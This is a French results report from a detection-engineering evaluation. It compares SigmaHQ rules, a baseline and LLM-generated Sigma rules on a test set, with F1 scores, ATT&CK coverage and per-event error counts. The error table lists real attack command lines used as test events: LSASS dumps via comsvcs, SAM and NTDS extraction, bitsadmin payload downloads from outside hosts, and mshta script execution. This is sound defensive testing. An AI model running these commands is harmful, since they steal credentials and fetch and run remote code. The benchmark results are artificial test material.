# Résultats sur le lot test2

Fichier écrit par `python -m sigmaforge.final`.

## Comparaison des approches

| Approche | Règles valides | Précision | Rappel | F1 | Fausses alertes par règle |
|---|---|---|---|---|---|
| Règle SigmaHQ | 5/5 | 80% | 88% | 83% | 1.8 |
| Baseline adaptée | 5/5 | 80% | 100% | 89% | 2.0 |
| V1 LLM seul, premier essai | 5/15 | 87% | 28% | 43% | 0.3 |
| V1 LLM seul | 11/15 | 87% | 66% | 75% | 0.8 |
| V1 LLM + RAG, premier essai | 10/15 | 84% | 18% | 29% | 0.3 |
| V1 LLM + RAG | 15/15 | 79% | 67% | 72% | 1.4 |
| V2 LLM seul, premier essai | 14/15 | 85% | 71% | 77% | 1.0 |
| V2 LLM seul | 15/15 | 85% | 76% | 80% | 1.1 |
| V2 LLM + RAG, premier essai | 15/15 | 72% | 65% | 68% | 2.0 |
| V2 LLM + RAG | 15/15 | 76% | 81% | 78% | 2.1 |
| V2 adaptation, premier essai | 15/15 | 82% | 82% | 82% | 1.4 |
| V2 adaptation | 15/15 | 74% | 95% | 83% | 2.7 |
| V2 adaptation (mimo), premier essai | 15/15 | 82% | 82% | 82% | 1.4 |
| V2 adaptation (mimo) | 15/15 | 82% | 87% | 84% | 1.5 |
| V2 adaptation (qwen2.5), premier essai | 15/15 | 82% | 82% | 82% | 1.4 |
| V2 adaptation (qwen2.5) | 15/15 | 83% | 82% | 83% | 1.3 |
| V2 sélection | 5/5 | 75% | 95% | 84% | 2.6 |

## Couverture ATT&CK

Part des attaques détectées, par technique.

| Technique | Scénario | Règle SigmaHQ | Baseline adaptée | V1 LLM seul, premier essai | V1 LLM seul | V1 LLM + RAG, premier essai | V1 LLM + RAG | V2 LLM seul, premier essai | V2 LLM seul | V2 LLM + RAG, premier essai | V2 LLM + RAG | V2 adaptation, premier essai | V2 adaptation | V2 adaptation (mimo), premier essai | V2 adaptation (mimo) | V2 adaptation (qwen2.5), premier essai | V2 adaptation (qwen2.5) | V2 sélection |
|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|
| T1003.001 | Copie de la mémoire de LSASS par comsvcs | 100% | 100% | 29% | 54% | 0% | 67% | 75% | 75% | 0% | 50% | 100% | 100% | 100% | 100% | 100% | 100% | 100% |
| T1003.002 | Copie de la base SAM par reg.exe | 100% | 100% | 0% | 33% | 33% | 88% | 92% | 92% | 100% | 100% | 100% | 100% | 100% | 100% | 100% | 100% | 100% |
| T1003.003 | Copie de la base NTDS par ntdsutil | 100% | 100% | 46% | 79% | 0% | 62% | 67% | 67% | 88% | 88% | 100% | 100% | 100% | 100% | 100% | 100% | 100% |
| T1197 | Téléchargement par bitsadmin | 100% | 100% | 0% | 67% | 25% | 42% | 83% | 88% | 50% | 79% | 88% | 88% | 88% | 88% | 88% | 88% | 88% |
| T1218.005 | Exécution de script par mshta | 38% | 100% | 67% | 96% | 29% | 75% | 38% | 58% | 88% | 88% | 25% | 88% | 25% | 46% | 25% | 25% | 88% |

## Erreurs

Nombre de règles qui se trompent sur chaque événement.

| Événement | Erreur | Commande | Règle SigmaHQ | Baseline adaptée | V1 LLM seul, premier essai | V1 LLM seul | V1 LLM + RAG, premier essai | V1 LLM + RAG | V2 LLM seul, premier essai | V2 LLM seul | V2 LLM + RAG, premier essai | V2 LLM + RAG | V2 adaptation, premier essai | V2 adaptation | V2 adaptation (mimo), premier essai | V2 adaptation (mimo) | V2 adaptation (qwen2.5), premier essai | V2 adaptation (qwen2.5) | V2 sélection |
|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|
| t1003_001_lsass-test2-a1 | attaque ratée | `rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump 588 C:\Windows\Temp\debug.out full` | 0/1 | 0/1 | 2/3 | 1/3 | 3/3 | 0/3 | 0/3 | 0/3 | 3/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_001_lsass-test2-a2 | attaque ratée | `"C:\Windows\System32\rundll32.exe" C:\Windows\System32\comsvcs.dll, #24 884 \Windows\Temp\cache.dat full` | 0/1 | 0/1 | 2/3 | 1/3 | 3/3 | 1/3 | 0/3 | 0/3 | 3/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_001_lsass-test2-a3 | attaque ratée | `rundll32 "C:\Windows\System32\comsvcs.dll",MiniDump 1032 "C:\Users\Public\mem.zip" full` | 0/1 | 0/1 | 2/3 | 1/3 | 3/3 | 0/3 | 0/3 | 0/3 | 3/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_001_lsass-test2-a4 | attaque ratée | `rundll32 comsvcs,MiniDump 612 C:\Windows\Temp\sv.dmp full` | 0/1 | 0/1 | 2/3 | 2/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_001_lsass-test2-a5 | attaque ratée | `rundll32.exe c:\windows\system32\comsvcs.dll,#+0000024 756 c:\users\public\documents\lsa.log full` | 0/1 | 0/1 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_001_lsass-test2-a6 | attaque ratée | `rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump 648 D:\share\out.bin full` | 0/1 | 0/1 | 2/3 | 1/3 | 3/3 | 0/3 | 0/3 | 0/3 | 3/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_001_lsass-test2-a7 | attaque ratée | `RUNDLL32.EXE C:\WINDOWS\SYSTEM32\COMSVCS.DLL, MiniDump 704 C:\PerfLogs\p.tmp FULL` | 0/1 | 0/1 | 2/3 | 1/3 | 3/3 | 0/3 | 0/3 | 0/3 | 3/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_001_lsass-test2-a8 | attaque ratée | `rundll32.exe comsvcs.dll,#24 920 C:\ProgramData\Microsoft\Crypto\x.log full` | 0/1 | 0/1 | 2/3 | 1/3 | 3/3 | 1/3 | 0/3 | 0/3 | 3/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_001_lsass-test2-n1 | fausse alerte | `"C:\WINDOWS\system32\rundll32.exe" keymgr,KRShowKeyMgr` | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_001_lsass-test2-n4 | fausse alerte | `rundll32.exe user32.dll,LockWorkStation` | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_001_lsass-test2-n5 | fausse alerte | `rundll32.exe advapi32.dll,ProcessIdleTasks` | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_001_lsass-test2-n6 | fausse alerte | `rundll32.exe C:\Windows\System32\zipfldr.dll,RouteTheCall C:\Users\a.martin\Desktop\rapport.zip` | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_001_lsass-test2-n7 | fausse alerte | `rundll32.exe C:\Windows\System32\url.dll,FileProtocolHandler https://intranet.corp.local/rh/conges` | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_001_lsass-test2-n8 | fausse alerte | `rundll32.exe sysdm.cpl,EditEnvironmentVariables` | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_002_sam-test2-a1 | attaque ratée | `"reg" save HKLM\security\policy\secrets C:\Users\frack113\AppData\Local\Temp\secrets /y` | 0/1 | 0/1 | 3/3 | 2/3 | 2/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_002_sam-test2-a2 | attaque ratée | `reg.exe save "HKLM\SAM" "C:\Windows\Temp\s.hiv" /y` | 0/1 | 0/1 | 3/3 | 2/3 | 2/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_002_sam-test2-a3 | attaque ratée | `reg save HKLM\SYSTEM "C:\Users\Public\Libraries\sys.hive"` | 0/1 | 0/1 | 3/3 | 2/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_002_sam-test2-a4 | attaque ratée | `"C:\Windows\system32\reg.exe" SAVE HKEY_LOCAL_MACHINE\SAM \\10.20.4.15\share$\sam.save` | 0/1 | 0/1 | 3/3 | 2/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_002_sam-test2-a5 | attaque ratée | `reg.exe export HKLM\SECURITY C:\ProgramData\sec.reg /y` | 0/1 | 0/1 | 3/3 | 2/3 | 2/3 | 0/3 | 2/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_002_sam-test2-a6 | attaque ratée | `reg save hklm\sam sam.bak /y` | 0/1 | 0/1 | 3/3 | 2/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_002_sam-test2-a7 | attaque ratée | `reg save hklm\system c:\temp\system.save /y` | 0/1 | 0/1 | 3/3 | 2/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_002_sam-test2-a8 | attaque ratée | `C:\Windows\SysWOW64\reg.exe SAVE HKLM\SAM C:\Windows\Temp\sam.hiv` | 0/1 | 0/1 | 3/3 | 2/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_002_sam-test2-n1 | fausse alerte | `reg  query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v CurrentBuildNumber` | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_002_sam-test2-n2 | fausse alerte | `reg  query HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Nls\Language` | 0/1 | 0/1 | 0/3 | 1/3 | 1/3 | 1/3 | 3/3 | 3/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_002_sam-test2-n3 | fausse alerte | `reg export HKLM\SOFTWARE\Policies\Contoso C:\Backup\contoso_policy.reg /y` | 0/1 | 0/1 | 0/3 | 1/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_002_sam-test2-n4 | fausse alerte | `reg save HKCU\Software\SimonTatham C:\Users\a.martin\Documents\putty.hiv /y` | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_002_sam-test2-n5 | fausse alerte | `reg export "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" C:\Temp\winlogon_backup.reg /y` | 0/1 | 0/1 | 0/3 | 1/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_002_sam-test2-n6 | fausse alerte | `reg add HKLM\SOFTWARE\Contoso\Agent /v SiteCode /t REG_SZ /d PAR01 /f` | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_002_sam-test2-n7 | fausse alerte | `reg save HKLM\SOFTWARE\Contoso\Inventory D:\Sauvegardes\inv.hiv /y` | 0/1 | 0/1 | 0/3 | 1/3 | 0/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_002_sam-test2-n8 | fausse alerte | `reg query HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters /v Hostname` | 0/1 | 0/1 | 0/3 | 0/3 | 1/3 | 1/3 | 2/3 | 3/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_003_ntds-test2-a1 | attaque ratée | `ntdsutil.exe "activate instance ntds" ifm "create full C:\Windows\Temp\n" quit quit` | 0/1 | 0/1 | 2/3 | 1/3 | 3/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_003_ntds-test2-a2 | attaque ratée | `ntdsutil "ac i ntds" "ifm" "create sysvol full c:\perflogs\ifm" q q` | 0/1 | 0/1 | 2/3 | 1/3 | 3/3 | 1/3 | 1/3 | 1/3 | 1/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_003_ntds-test2-a3 | attaque ratée | `ntdsutil.exe "ac i ntds" ifm "create full \\10.1.2.3\dump$\ifm" q q` | 0/1 | 0/1 | 2/3 | 1/3 | 3/3 | 1/3 | 1/3 | 1/3 | 1/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_003_ntds-test2-a4 | attaque ratée | `NTDSUTIL.EXE "AC I NTDS" "IFM" "CREATE FULL C:\USERS\PUBLIC\X" "Q" "Q"` | 0/1 | 0/1 | 1/3 | 0/3 | 3/3 | 1/3 | 1/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_003_ntds-test2-a5 | attaque ratée | `C:\Windows\System32\ntdsutil.exe "activate instance ntds" "ifm" "create full C:\ProgramData\ifm_dc01" "q" "q"` | 0/1 | 0/1 | 2/3 | 1/3 | 3/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_003_ntds-test2-a6 | attaque ratée | `ntdsutil "ac i ntds" "ifm" "create rodc C:\Temp\r" q q` | 0/1 | 0/1 | 1/3 | 0/3 | 3/3 | 2/3 | 3/3 | 3/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_003_ntds-test2-a7 | attaque ratée | `"C:\Windows\system32\ntdsutil.exe" "ac i ntds" "ifm" "create full C:\Users\svc_bkp\AppData\Local\Temp\i" q q` | 0/1 | 0/1 | 1/3 | 0/3 | 3/3 | 1/3 | 1/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_003_ntds-test2-a8 | attaque ratée | `ntdsutil "ac i ntds" "ifm" "create full C:\Windows\debug\ifm" "q" "q"` | 0/1 | 0/1 | 2/3 | 1/3 | 3/3 | 1/3 | 1/3 | 1/3 | 1/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1003_003_ntds-test2-n2 | fausse alerte | `ntdsutil "ac i ntds" "files" "info" q q` | 1/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 1/1 |
| t1003_003_ntds-test2-n3 | fausse alerte | `ntdsutil "ac i ntds" "semantic database analysis" "go" q q` | 1/1 | 1/1 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 1/1 |
| t1003_003_ntds-test2-n4 | fausse alerte | `ntdsutil "ac i ntds" "files" "integrity" q q` | 1/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 1/1 |
| t1003_003_ntds-test2-n5 | fausse alerte | `ntdsutil "ac i ntds" "ifm" "create full D:\Sauvegardes\IFM_DC01" q q` | 1/1 | 1/1 | 1/3 | 2/3 | 0/3 | 2/3 | 2/3 | 2/3 | 2/3 | 2/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 1/1 |
| t1003_003_ntds-test2-n8 | fausse alerte | `ntdsutil "snapshot" "activate instance ntds" "list all" q q` | 1/1 | 1/1 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 1/1 |
| t1197_bitsadmin-test2-a1 | attaque ratée | `bitsadmin  /transfer n https://raw.githubusercontent.com/redcanaryco/atomic-red-team/refs/heads/master/atomics/T1047/bin/calc.dll C:\Users\Public\Music\calc.dll` | 0/1 | 0/1 | 3/3 | 1/3 | 2/3 | 2/3 | 0/3 | 0/3 | 2/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1197_bitsadmin-test2-a2 | attaque ratée | `bitsadmin  /transfer n https://github.com/redcanaryco/atomic-red-team/raw/master/atomics/T1047/bin/calc.dll C:\Users\Public\calc.dll` | 0/1 | 0/1 | 3/3 | 1/3 | 2/3 | 2/3 | 0/3 | 0/3 | 2/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1197_bitsadmin-test2-a3 | attaque ratée | `bitsadmin.exe /transfer job1 /download /priority high http://185.220.101.45/payload.exe C:\Users\a.martin\AppData\Local\Temp\p.exe` | 0/1 | 0/1 | 3/3 | 1/3 | 2/3 | 1/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1197_bitsadmin-test2-a4 | attaque ratée | `BITSADMIN /TRANSFER "Updater" https://cdn-update-check.example.net/svc.dll C:\Users\jdoe\AppData\Local\Temp\svc.dll` | 0/1 | 0/1 | 3/3 | 1/3 | 2/3 | 2/3 | 0/3 | 0/3 | 2/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1197_bitsadmin-test2-a5 | attaque ratée | `bitsadmin.exe /addfile dl http://45.9.148.12/a.exe C:\Users\Public\Downloads\a.exe` | 0/1 | 0/1 | 3/3 | 1/3 | 3/3 | 2/3 | 3/3 | 1/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1197_bitsadmin-test2-a6 | attaque ratée | `"C:\Windows\System32\bitsadmin.exe" /transfer m /download https://paste.example.org/raw/9fK2 C:\Users\Public\Documents\m.ps1` | 0/1 | 0/1 | 3/3 | 1/3 | 2/3 | 1/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1197_bitsadmin-test2-a7 | attaque ratée | `bitsadmin /transfer q /download http://files.badhost.top:8080/s.exe C:\Users\jdoe\Downloads\s.exe` | 0/1 | 0/1 | 3/3 | 1/3 | 3/3 | 3/3 | 1/3 | 2/3 | 1/3 | 2/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 1/1 |
| t1197_bitsadmin-test2-a8 | attaque ratée | `bitsadmin /transfer job /download https://203.0.113.77/stage2.bin C:\Users\Public\Libraries\s2.bin` | 0/1 | 0/1 | 3/3 | 1/3 | 2/3 | 1/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1197_bitsadmin-test2-n2 | fausse alerte | `bitsadmin /transfer WUpatch /download /priority low https://download.microsoft.com/download/a/b/KB5034441.msu C:\Windows\Temp\KB5034441.msu` | 1/1 | 1/1 | 0/3 | 0/3 | 0/3 | 0/3 | 3/3 | 2/3 | 2/3 | 0/3 | 3/3 | 0/3 | 3/3 | 0/3 | 3/3 | 3/3 | 0/1 |
| t1197_bitsadmin-test2-n3 | fausse alerte | `bitsadmin /transfer inv /download \\deploy01\apps\agent\setup.msi C:\Windows\Temp\agent.msi` | 1/1 | 1/1 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 2/3 | 1/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 2/3 | 1/1 |
| t1197_bitsadmin-test2-n7 | fausse alerte | `bitsadmin /transfer AgentCfg /download https://updates.contoso.local/agent/config.xml "C:\Program Files\Contoso Agent\config.xml"` | 1/1 | 1/1 | 0/3 | 0/3 | 0/3 | 0/3 | 2/3 | 1/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1218_005_mshta-test2-a1 | attaque ratée | `mshta vbscript:Execute("CreateObject(""WScript.Shell"").Run ""cmd /c whoami > C:\Users\Public\w.txt"",0:close")` | 1/1 | 0/1 | 1/3 | 0/3 | 2/3 | 1/3 | 1/3 | 0/3 | 0/3 | 0/3 | 3/3 | 1/3 | 3/3 | 1/3 | 3/3 | 3/3 | 0/1 |
| t1218_005_mshta-test2-a2 | attaque ratée | `mshta.exe https://cdn.fileshare-docs.net/invoice.hta` | 0/1 | 0/1 | 1/3 | 0/3 | 2/3 | 1/3 | 2/3 | 2/3 | 0/3 | 0/3 | 3/3 | 0/3 | 3/3 | 3/3 | 3/3 | 3/3 | 0/1 |
| t1218_005_mshta-test2-a3 | attaque ratée | `mshta.exe C:\Users\a.martin\Downloads\update.hta` | 1/1 | 0/1 | 1/3 | 1/3 | 3/3 | 1/3 | 3/3 | 3/3 | 0/3 | 0/3 | 3/3 | 0/3 | 3/3 | 2/3 | 3/3 | 3/3 | 0/1 |
| t1218_005_mshta-test2-a4 | attaque ratée | `"C:\Windows\System32\mshta.exe" http://198.51.100.23/a` | 0/1 | 0/1 | 1/3 | 0/3 | 2/3 | 1/3 | 2/3 | 1/3 | 3/3 | 3/3 | 3/3 | 1/3 | 3/3 | 3/3 | 3/3 | 3/3 | 1/1 |
| t1218_005_mshta-test2-a5 | attaque ratée | `MSHTA.EXE javascript:var s=new ActiveXObject("WScript.Shell");s.Run("powershell -w hidden -ep bypass -f C:\\Users\\Public\\r.ps1",0);close();` | 1/1 | 0/1 | 1/3 | 0/3 | 2/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1218_005_mshta-test2-a6 | attaque ratée | `mshta.exe "javascript:a=new ActiveXObject('Shell.Application');a.ShellExecute('cmd.exe','/c ipconfig /all > C:\\Users\\Public\\i.txt','','open',0);close()"` | 1/1 | 0/1 | 1/3 | 0/3 | 2/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1218_005_mshta-test2-a7 | attaque ratée | `mshta C:\Users\jdoe\AppData\Local\Temp\inv.hta` | 1/1 | 0/1 | 1/3 | 0/3 | 2/3 | 2/3 | 3/3 | 3/3 | 0/3 | 0/3 | 3/3 | 0/3 | 3/3 | 3/3 | 3/3 | 3/3 | 0/1 |
| t1218_005_mshta-test2-a8 | attaque ratée | `mshta vbscript:Close(Execute("GetObject(""script:https://pastebin.example.com/raw/Xk3p"")"))` | 0/1 | 0/1 | 1/3 | 0/3 | 2/3 | 0/3 | 2/3 | 1/3 | 0/3 | 0/3 | 3/3 | 1/3 | 3/3 | 1/3 | 3/3 | 3/3 | 0/1 |
| t1218_005_mshta-test2-n1 | fausse alerte | `mshta.exe "C:\Program Files\Contoso Helpdesk\launcher.hta"` | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 3/3 | 3/3 | 0/3 | 3/3 | 0/3 | 1/3 | 0/3 | 0/3 | 1/1 |
| t1218_005_mshta-test2-n2 | fausse alerte | `mshta.exe \\corp.local\NETLOGON\welcome.hta` | 0/1 | 1/1 | 0/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 3/3 | 3/3 | 0/3 | 3/3 | 0/3 | 0/3 | 0/3 | 0/3 | 1/1 |
| t1218_005_mshta-test2-n3 | fausse alerte | `"C:\Windows\System32\mshta.exe" "C:\Program Files (x86)\Canon\Setup\install.hta"` | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 1/3 | 1/3 | 0/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 |
| t1218_005_mshta-test2-n4 | fausse alerte | `mshta.exe vbscript:Close(MsgBox("Redemarrage planifie ce soir a 22h",64,"Service IT"))` | 0/1 | 1/1 | 2/3 | 3/3 | 1/3 | 3/3 | 2/3 | 3/3 | 3/3 | 3/3 | 0/3 | 2/3 | 0/3 | 2/3 | 0/3 | 0/3 | 1/1 |
| t1218_005_mshta-test2-n5 | fausse alerte | `mshta.exe "C:\ProgramData\Contoso\Inventory\inv_form.hta"` | 0/1 | 1/1 | 0/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 3/3 | 3/3 | 0/3 | 3/3 | 0/3 | 0/3 | 0/3 | 0/3 | 1/1 |
| t1218_005_mshta-test2-n6 | fausse alerte | `mshta.exe "http://intranet.corp.local/apps/timesheet.hta"` | 1/1 | 1/1 | 2/3 | 3/3 | 1/3 | 2/3 | 1/3 | 2/3 | 3/3 | 3/3 | 0/3 | 3/3 | 0/3 | 1/3 | 0/3 | 0/3 | 1/1 |
| t1218_005_mshta-test2-n7 | fausse alerte | `mshta.exe "C:\Program Files\Common Files\Vendor\eula.hta" /accept` | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 3/3 | 3/3 | 0/3 | 3/3 | 0/3 | 0/3 | 0/3 | 0/3 | 1/1 |
| t1218_005_mshta-test2-n8 | fausse alerte | `mshta.exe "C:\Program Files (x86)\HP\Support\diag_wizard.hta"` | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 3/3 | 3/3 | 0/3 | 3/3 | 0/3 | 1/3 | 0/3 | 0/3 | 1/1 |
